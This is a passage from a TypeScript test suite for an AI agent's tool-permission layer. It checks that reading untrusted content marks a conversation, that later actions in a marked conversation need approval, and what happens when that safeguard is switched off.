		h.db.close();
	}
});

test("the rule of two stays enforced by default and when the switch returns true", async () => {
	const h = setup();
	try {
		h.sources.markConversation("c", ["tool:vision"]);
		expect(await h.call("write_file")).toMatchObject({
			error: expect.stringContaining("this action needs approval"),
		});
		const explicit = fenceTools({
			tools: h.tools,
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			enforceRuleOfTwo: () => true,
		});
		expect(await execute(explicit, "write_file", {}, "explicit")).toMatchObject({
			error: expect.stringContaining("this action needs approval"),
		});
		expect(h.effects).toEqual([]);
	} finally {
		h.db.close();
	}
});

test("with the rule of two off, marked bash executes", async () => {
	const h = setup({ enforceRuleOfTwo: () => false });
	try {
		h.sources.markConversation("c", ["tool:vision"]);
		expect(await h.call("bash")).toEqual({ output: "unknown" });
		expect(h.effects).toEqual(["marked-before-bash"]);
	} finally {
		h.db.close();
	}
});

test("with the rule of two off, a marked chat's approvable action runs without filing", async () => {
	const h = setup({ enforceRuleOfTwo: () => false });
	try {
		h.sources.markConversation("c", ["tool:vision"]);
		let filings = 0;
		const tools = fenceTools({
			tools: h.tools,
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			fileActionRequest: () => {
				filings++;
				return { id: 1 };
			},
			enforceRuleOfTwo: () => false,
		});
		expect(await execute(tools, "write_file", {}, "write")).toEqual({ ok: true });
		expect(filings).toBe(0);
		expect(h.effects).toEqual(["write"]);
	} finally {
		h.db.close();
	}
});

test("with the rule of two off, an unmarked unbounded fetch executes", async () => {
	const h = setup();
	try {
		let executed = 0;
		const tools = fenceTools({
			tools: {
				fetch: defineTool({
					description: "fetch",
					input: z.object({}),
					execute: () => {
						executed++;
						return { result: "fetched" };
					},
				}),
			},
			convId: "d",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			enforceRuleOfTwo: () => false,
		});
		expect(await execute(tools, "fetch", {}, "fetch")).toEqual({ result: "fetched" });
		expect(executed).toBe(1);
	} finally {
		h.db.close();
	}
});

test("with the rule of two off, an untrusted read during an action is returned", async () => {
	const h = setup();
	try {
		let release!: () => void;
		const hold = new Promise<void>((resolve) => {
			release = resolve;
		});
		const tools = fenceTools({
			tools: {
				write_file: defineTool({
					description: "held write",
					input: z.object({}),
					execute: async () => {
						await hold;
						return { ok: true };
					},
				}),
				vision: defineTool({
					description: "local vision",
					input: z.object({}),
					policyContext: () => ({ destination: "local" }),
					execute: () => ({ text: "outside" }),
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			enforceRuleOfTwo: () => false,
		});
		const write = execute(tools, "write_file", {}, "write");
		await Promise.resolve();
		expect(await execute(tools, "vision", {}, "vision")).toEqual({ text: "outside" });
		expect(h.sources.isMarked("c")).toBe(true);
		release();
		await write;
	} finally {
		h.db.close();
	}
});

test("with the rule of two off, an untrusted read that finishes during an action is returned", async () => {
	const h = setup();
	try {
		let releaseRead!: () => void;
		let releaseWrite!: () => void;
		const readGate = new Promise<void>((resolve) => {
			releaseRead = resolve;
		});
		const writeGate = new Promise<void>((resolve) => {
			releaseWrite = resolve;
		});
		const tools = fenceTools({
			tools: {
				read_file: defineTool({
					description: "outside read",
					input: z.object({}),
					execute: async (_input, context) => {
						await readGate;
						context.noteRead?.({ trust: "untrusted", origins: ["web:example.test"] });
						return { content: "outside" };
					},
				}),
				write_file: defineTool({
					description: "held write",
					input: z.object({}),
					execute: async () => {
						await writeGate;
						return { ok: true };
					},
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			enforceRuleOfTwo: () => false,
		});
		const read = execute(tools, "read_file", {}, "read");
		await Promise.resolve();
		const write = execute(tools, "write_file", {}, "write");
		await Promise.resolve();
		releaseRead();
		expect(await read).toEqual({ content: "outside" });
		expect(h.sources.isMarked("c")).toBe(true);
		releaseWrite();
		await write;
	} finally {
		h.db.close();
	}
});

test("with the rule of two off, an untrusted read still marks the chat", async () => {
	const h = setup({ enforceRuleOfTwo: () => false });
	try {
		expect(await h.call("vision")).toEqual({ text: "outside" });
		expect(h.sources.isMarked("c")).toBe(true);
	} finally {
		h.db.close();
	}
});

test("with the rule of two off, a public chat still refuses non-public dispatch", async () => {
	const h = setupPublic();
	try {
		const fenced = h.fence(h.tools, { enforceRuleOfTwo: () => false });
		expect(Object.keys(fenced).sort()).toEqual(["fetch", "search"]);
		expect(await executeWith(fenced, "search", {}, "via-script", { viaScript: "s1" })).toEqual({
			error: "public work can only search and fetch",
		});
		expect(h.counts.search).toBe(0);
	} finally {
		h.db.close();
	}
});

test("with the rule of two off, public_lookup still files its approval card in a marked chat", async () => {
	const h = setup({ enforceRuleOfTwo: () => false });
	try {
		h.sources.markConversation("c", ["tool:vision"]);
		const conv = { id: "c", persona: "personal", agentType: null, parentId: null } as unknown as Conversation;
		const filed: { tool: string; input: unknown }[] = [];
		const brief = "Attention Is All You Need (Vaswani et al., 2017): find the arXiv page.";
		const tools = fenceTools({
			tools: {
				public_lookup: publicLookupTool(
					{
						spawnPublic: async () => {
							throw new Error("must not spawn before approval");
						},
						actionRequest: () => null,
						epochOf: () => {
							throw new Error("epoch must not be read before approval");
						},
					},
					conv,
				),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			fileActionRequest: (call) => {
				filed.push({ tool: call.tool, input: call.input });
				return { id: 42 };
			},
			enforceRuleOfTwo: () => false,
		});
		expect(await execute(tools, "public_lookup", { brief }, "call-1")).toMatchObject({ pending: 42 });
		expect(filed).toEqual([{ tool: "public_lookup", input: { brief } }]);
	} finally {
		h.db.close();
	}
});

test("the rule of two switch is read live between calls", async () => {
	const h = setup();
	try {
		h.sources.markConversation("c", ["tool:vision"]);
		let enforce = true;
		const tools = fenceTools({
			tools: h.tools,
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			enforceRuleOfTwo: () => enforce,
		});
		expect(await execute(tools, "write_file", {}, "first")).toMatchObject({
			error: expect.stringContaining("this action needs approval"),
		});
		expect(h.effects).toEqual([]);
		enforce = false;
		expect(await execute(tools, "write_file", {}, "second")).toEqual({ ok: true });
		expect(h.effects).toEqual(["write"]);
	} finally {
		h.db.close();
	}
});

test("with the rule of two off, a marked fetch logs the refusal it bypassed, not a filing", async () => {
	const h = setup();
	const info = spyOn(log, "info");
	try {
		h.sources.markConversation("c", ["test"]);
		const tools = fenceTools({
			tools: {
				fetch: defineTool({
					description: "fetch",
					input: z.object({}),
					execute: () => ({ result: "fetched" }),
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			fileActionRequest: () => ({ id: 1 }),
			enforceRuleOfTwo: () => false,
		});
		expect(await execute(tools, "fetch", {}, "fetch")).toEqual({ result: "fetched" });
		const allowed = info.mock.calls.filter(([msg]) => msg === "rule of two off: call allowed");
		expect(allowed.map(([, fields]) => (fields as { would: string }).would)).toEqual(["refuse"]);
	} finally {
		info.mockRestore();
		h.db.close();
	}
});

test("with the rule of two off, a call skipped for a waiting steer logs no bypass", async () => {
	const h = setup();
	const info = spyOn(log, "info");
	try {
		h.sources.markConversation("c", ["test"]);
		let executed = 0;
		const tools = fenceTools({
			tools: {
				bash: defineTool({
					description: "bash",
					input: z.object({}),
					execute: () => {
						executed++;
						return { ok: true };
					},
				}),
			},
			convId: "c",
			epoch: 1,
			journal: undefined,
			checkAuthority: () => {},
			sources: h.sources,
			steerWaiting: () => true,
			enforceRuleOfTwo: () => false,
		});
		await execute(tools, "bash", {}, "bash");
		expect(executed).toBe(0);
		expect(info.mock.calls.filter(([msg]) => msg === "rule of two off: call allowed")).toEqual([]);
	} finally {
		info.mockRestore();
		h.db.close();
	}
});

test("a marked chat still lets a scheduled turn report its outcome, but not change programs", async () => {
	const db = new Database(":memory:");
	db.run(`CREATE TABLE conversations (id TEXT PRIMARY KEY, outside_mark_seq INTEGER, outside_mark_origins TEXT, sources_tracked INTEGER NOT NULL DEFAULT 0)`);
	db.run("CREATE TABLE events (conversation_id TEXT, seq INTEGER)");
	db.run("INSERT INTO conversations(id, sources_tracked) VALUES ('c', 1)");
	const sources = openSources(db);
	sources.markConversation("c", ["schedule"]);
	const ran: string[] = [];
	const fenced = fenceTools({
		tools: {
			program: defineTool({
				description: "program",
				input: z.object({ action: z.string() }).passthrough(),
				execute: (input: { action: string }) => {
					ran.push(input.action);
					return { ok: true };
				},
			}),
		},
		convId: "c",
		epoch: 1,
		journal: undefined,
		checkAuthority: () => {},
		sources,
		enforceRuleOfTwo: () => true,
	});
	try {
		expect(await execute(fenced, "program", { action: "report", runId: 1, outcome: "blocked", reason: "no access" }, "r"))
			.toEqual({ ok: true });
		expect(await execute(fenced, "program", { action: "report", runId: 2, outcome: "done", reason: "ok", message: "read this" }, "m"))
			.toMatchObject({ error: expect.stringContaining("Approval can't unblock it") });
		expect(await execute(fenced, "program", { action: "toggle", id: 1 }, "t"))
			.toMatchObject({ error: expect.stringContaining("Approval can't unblock it") });
		expect(ran).toEqual(["report"]);
	} finally {
		db.close();
	}
});

function policed(
	defs: Record<string, { rule: ToolRule; run: (options: ToolCallContext) => unknown; command?: boolean }>,
	extra: Partial<Parameters<typeof fenceTools>[0]> = {},
) {
	const h = setup();
	const tools = fenceTools({
		tools: Object.fromEntries(
			Object.entries(defs).map(([name, def]) => [
				name,
				defineTool({ description: name, input: z.object({}), execute: (_input, options) => def.run(options) }),
			]),
		),
		convId: "c",
		epoch: 1,
		journal: undefined,
		checkAuthority: () => {},
		sources: h.sources,
		policyOf: (name) => ({
			...policyOf(name),
			command: defs[name]?.command === true,
			approvable: true,
			alwaysApprove: false,
			rule: () => defs[name]!.rule,
		}),
		...extra,
	});
	const call = async (name: string, id = name, more: { viaScript?: string; viaBash?: string } = {}): Promise<unknown> =>
		await executeWith(tools, name, {}, id, more);
	return { ...h, call };
}

const look: ToolRule = { read: "lookup", acts: false };
const write: ToolRule = { read: "none", acts: true };

test("a lookup that does not say where its answer came from marks the chat", async () => {
	const h = policed({ look: { rule: look, run: () => "found" } });
	await h.call("look");
	expect(h.sources.isMarked("c")).toBe(true);
});

test("one untrusted source among several marks the chat, whatever is read after it", async () => {
	const h = policed({
		look: {
			rule: look,
			run: (options) => {
				options.noteRead?.({ trust: "untrusted", origins: ["web"] });
				options.noteRead?.({ trust: "trusted", origins: ["note"] });
				return "found";
			},
		},
	});
	await h.call("look");
	expect(h.sources.isMarked("c")).toBe(true);
});

test("an untrusted lookup that lands while a write runs is withheld, and allowed once the write ends", async () => {
	const gate = deferred<void>();
	const h = policed({
		send: { rule: write, run: () => gate.promise.then(() => "sent") },
		look: { rule: look, run: () => "found" },
	});
	const sending = h.call("send");
	expect(await h.call("look", "l1")).toMatchObject({ error: expect.stringContaining("action is in flight") });
	gate.resolve();
	await sending;
	expect(await h.call("look", "l2")).toBe("found");
});

test("a write that throws at once no longer counts as running", async () => {
	const h = policed({
		send: {
			rule: write,
			run: () => {
				throw new Error("disk full");
			},
		},
		read: { rule: { read: "untrusted", acts: false }, run: () => "page" },
	});
	await expect(h.call("send")).rejects.toThrow("disk full");
	expect(await h.call("read")).toBe("page");
});

test("a request that could not be filed does not block the next one", async () => {
	let tries = 0;
	const h = policed(
		{ send: { rule: write, run: () => "sent" } },
		{
			fileActionRequest: async () => {
				if (tries++ === 0) throw new Error("card store busy");
				return { id: 7 };
			},
		},
	);
	h.sources.markConversation("c", ["web"]);
	await expect(h.call("send", "s1")).rejects.toThrow("card store busy");
	expect(await h.call("send", "s2")).toMatchObject({ pending: 7 });
});

test("a filed request is journaled as its call's result, so recovery does not file it again", async () => {
	const results: unknown[] = [];
	const journal = {
		noteToolDispatch() {},
		noteToolResult: (runId: string, callId: string, value: unknown) => results.push([runId, callId, value]),
		noteToolError() {},
	} as unknown as TurnJournal;
	const h = policed(
		{ send: { rule: write, run: () => "sent" } },
		{ journal, runId: "run-1", fileActionRequest: () => ({ id: 7 }) },
	);
	h.sources.markConversation("c", ["web"]);
	await h.call("send", "s1");
	expect(results).toEqual([["run-1", "s1", expect.objectContaining({ pending: 7 })]]);
});

test("a command run from inside bash cannot file a request once the chat turns out to be marked", async () => {
	const gate = deferred<void>();
	const filed: string[] = [];
	const h = policed(
		{
			bash: { rule: write, run: () => gate.promise.then(() => "done") },
			send: { rule: write, run: () => "sent", command: true },
		},
		{
			fileActionRequest: ({ tool }) => {
				filed.push(tool);
				return { id: 7 };
			},
		},
	);
	const running = h.call("bash", "b1");
	h.sources.markConversation("c", ["wake"]);
	expect(await h.call("send", "s1", { viaBash: "b1" })).toHaveProperty("error");
	expect(filed).toEqual([]);
	gate.resolve();
	await running;
});

test("a command naming a bash call that is not running counts as its own call", async () => {
	const h = policed({ read: { rule: { read: "untrusted", acts: false }, run: () => "page", command: true } });
	await h.call("read", "r1", { viaBash: "ended" });
	expect(h.sources.isMarked("c")).toBe(true);
});

test("a file going to your own chat does not hide a read made beside it", async () => {
	const { sources } = setup();
	sources.markConversation("c", ["web:example.test"]);
	const gate = deferred<void>();
	const fenced = fenceTools({
		tools: {
			send_file: defineTool({
				description: "send",
				input: z.object({}),
				execute: async () => {
					await gate.promise;
					return { sent: "a.txt" };
				},
			}),
			read_file: defineTool({
				description: "read",
				input: z.object({}),
				execute: (_input, options) => {
					options.noteRead?.({ trust: "untrusted", origins: ["unknown"] });
					return { text: "file words" };
				},
			}),
		},
		convId: "c",
		epoch: 1,
		journal: undefined,
		checkAuthority: () => {},
		sources,
		operatorChat: () => true,
	});
	const sending = Promise.resolve(execute(fenced, "send_file", {}, "send"));
	const read = await execute(fenced, "read_file", {}, "read");
	gate.resolve();
	expect(await sending).toEqual({ sent: "a.txt" });
	expect(read).toEqual({ text: "file words" });
});
